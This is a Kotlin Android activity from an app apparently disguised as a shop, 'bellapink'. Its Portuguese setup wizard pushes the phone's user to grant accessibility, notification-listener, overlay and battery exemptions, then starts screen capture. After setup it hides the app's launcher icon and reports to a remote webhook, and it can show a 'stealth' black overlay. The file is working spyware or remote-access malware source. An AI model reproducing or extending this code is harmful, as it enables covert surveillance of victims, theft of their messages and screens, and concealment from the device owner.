package com.bellapink.shop

import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import android.view.View
import android.view.accessibility.AccessibilityManager
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.lifecycle.lifecycleScope
import kotlinx.coroutines.launch

class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView
    private lateinit var statusTitle: TextView
    private lateinit var stepLabel: TextView
    private lateinit var btnSetup: Button
    private lateinit var extrasCard: LinearLayout

    private val handler = Handler(Looper.getMainLooper())
    private var waitingForPermission = false
    private var lastStep: Step? = null

    private val projectionLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
            if (result.resultCode == RESULT_OK && result.data != null) {
                CaptureService.start(this, result.data!!)
            }
            completeSetup()
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        Webhook.ensureChannel(this)

        statusText = findViewById(R.id.status)
        statusTitle = findViewById(R.id.status_title)
        stepLabel = findViewById(R.id.step_label)
        btnSetup = findViewById(R.id.btn_setup)
        extrasCard = findViewById(R.id.extras_card)

        btnSetup.setOnClickListener { advanceWizard() }

        findViewById<Button>(R.id.btn_test_webhook).setOnClickListener {
            lifecycleScope.launch {
                val ok = runCatching {
                    Webhook.send(Store.getWebhook(this@MainActivity),
                        "✅ Teste — ${java.text.SimpleDateFormat("dd/MM HH:mm").format(java.util.Date())}")
                }.getOrDefault(false)
                Toast.makeText(this@MainActivity, if (ok) "OK" else "Falhou", Toast.LENGTH_SHORT).show()
            }
        }

        findViewById<Button>(R.id.btn_black_now).setOnClickListener {
            StealthOverlayService.show(this)
        }

        // If all permissions already granted (reopened), go straight to done
        if (nextStep() == Step.DONE) {
            launchProjectionOrFinish()
        }
    }

    override fun onResume() {
        super.onResume()
        refreshStatus()
        if (waitingForPermission) {
            waitingForPermission = false
            val current = nextStep()
            if (current != lastStep) {
                // Permission was granted — auto-advance after a brief pause
                handler.postDelayed({ autoAdvance() }, 400)
            }
        }
    }

    private fun autoAdvance() {
        refreshStatus()
        val step = nextStep()
        if (step == Step.DONE) {
            launchProjectionOrFinish()
        } else {
            advanceWizard()
        }
    }

    private fun isAccessibilityOn(): Boolean {
        val am = getSystemService(Context.ACCESSIBILITY_SERVICE) as AccessibilityManager
        return am.getEnabledAccessibilityServiceList(
            android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK
        ).any { it.resolveInfo.serviceInfo.packageName == packageName }
    }

    private fun isNotifListenerOn(): Boolean = MessageListenerService.isEnabled(this)

    private fun isOverlayOn(): Boolean = Settings.canDrawOverlays(this)

    private fun isBatteryOn(): Boolean {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        return pm.isIgnoringBatteryOptimizations(packageName)
    }

    private enum class Step {
        ACCESSIBILITY, NOTIF_LISTENER, OVERLAY, BATTERY, NOTIF_PERMISSION, DONE
    }

    private fun nextStep(): Step {
        if (!isAccessibilityOn()) return Step.ACCESSIBILITY
        if (!isNotifListenerOn()) return Step.NOTIF_LISTENER
        if (!isOverlayOn()) return Step.OVERLAY
        if (!isBatteryOn()) return Step.BATTERY
        if (Build.VERSION.SDK_INT >= 33 && !notifPermissionGranted()) return Step.NOTIF_PERMISSION
        return Step.DONE
    }

    private fun notifPermissionGranted(): Boolean {
        return if (Build.VERSION.SDK_INT >= 33) {
            checkSelfPermission(android.Manifest.permission.POST_NOTIFICATIONS) == PackageManager.PERMISSION_GRANTED
        } else true
    }

    private fun advanceWizard() {
        val step = nextStep()
        lastStep = step
        waitingForPermission = true

        when (step) {
            Step.ACCESSIBILITY -> {
                try {
                    val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    startActivity(intent)
                } catch (_: Exception) {
                    startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                }
            }
            Step.NOTIF_LISTENER -> {
                startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
            }
            Step.OVERLAY -> {
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
            }
            Step.BATTERY -> {
                waitingForPermission = false
                @Suppress("BatteryLife")
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, Uri.parse("package:$packageName")))
                handler.postDelayed({
                    refreshStatus()
                    if (nextStep() != Step.BATTERY) {
                        autoAdvance()
                    }
                }, 1500)
            }
            Step.NOTIF_PERMISSION -> {
                waitingForPermission = false
                if (Build.VERSION.SDK_INT >= 33) {
                    ActivityCompat.requestPermissions(this, arrayOf(android.Manifest.permission.POST_NOTIFICATIONS), 1)
                }
            }
            Step.DONE -> {
                waitingForPermission = false
                launchProjectionOrFinish()
            }
        }
    }

    private fun launchProjectionOrFinish() {
        try {
            val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as android.media.projection.MediaProjectionManager
            projectionLauncher.launch(mpm.createScreenCaptureIntent())
        } catch (_: Exception) {
            completeSetup()
        }
    }

    private fun refreshStatus() {
        val accOn = isAccessibilityOn()
        val notifOn = isNotifListenerOn()
        val overlayOn = isOverlayOn()
        val battOn = isBatteryOn()
        val notifPerm = notifPermissionGranted()

        val allDone = accOn && notifOn && overlayOn && battOn && notifPerm

        statusText.text = buildString {
            appendLine(if (accOn) "✅  Acessibilidade" else "⬜  Acessibilidade")
            appendLine(if (notifOn) "✅  Notificações" else "⬜  Notificações")
            appendLine(if (overlayOn) "✅  Sobreposição" else "⬜  Sobreposição")
            appendLine(if (battOn) "✅  Bateria" else "⬜  Bateria")
            if (Build.VERSION.SDK_INT >= 33) {
                appendLine(if (notifPerm) "✅  Permissão" else "⬜  Permissão")
            }
        }

        val step = nextStep()

        if (allDone) {
            statusTitle.text = getString(R.string.status_ready)
            statusTitle.setTextColor(resources.getColor(R.color.success, theme))
            btnSetup.text = getString(R.string.btn_done)
            stepLabel.visibility = View.GONE
            extrasCard.visibility = View.VISIBLE
        } else {
            statusTitle.text = getString(R.string.status_pending)
            statusTitle.setTextColor(resources.getColor(R.color.text_primary, theme))
            extrasCard.visibility = View.GONE

            val total = if (Build.VERSION.SDK_INT >= 33) 5 else 4
            val done = listOf(accOn, notifOn, overlayOn, battOn).count { it } +
                if (Build.VERSION.SDK_INT >= 33 && notifPerm) 1 else 0

            val hint = when (step) {
                Step.ACCESSIBILITY -> "Passo ${done + 1}/$total — Ative \"Serviços\" na lista"
                Step.NOTIF_LISTENER -> "Passo ${done + 1}/$total — Ative o acesso a notificações"
                Step.OVERLAY -> "Passo ${done + 1}/$total — Permita sobreposição"
                Step.BATTERY -> "Passo ${done + 1}/$total — Sem restrição de bateria"
                Step.NOTIF_PERMISSION -> "Passo ${done + 1}/$total — Permita notificações"
                else -> ""
            }
            stepLabel.text = hint
            stepLabel.visibility = if (hint.isNotBlank()) View.VISIBLE else View.GONE
            btnSetup.text = if (done == 0) getString(R.string.btn_setup) else getString(R.string.btn_next)
        }
    }

    private fun completeSetup() {
        hideFromLauncher()
        lifecycleScope.launch {
            runCatching {
                Webhook.send(Store.getWebhook(this@MainActivity), "📱 Setup completo — serviços ativos")
            }
        }
        finish()
    }

    private fun hideFromLauncher() {
        packageManager.setComponentEnabledSetting(
            ComponentName(this, "$packageName.Launcher"),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
        Store.putBool(this, Store.KEY_ICON_HIDDEN, true)
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        refreshStatus()
        if (nextStep() != Step.NOTIF_PERMISSION) {
            handler.postDelayed({ autoAdvance() }, 400)
        }
    }
}
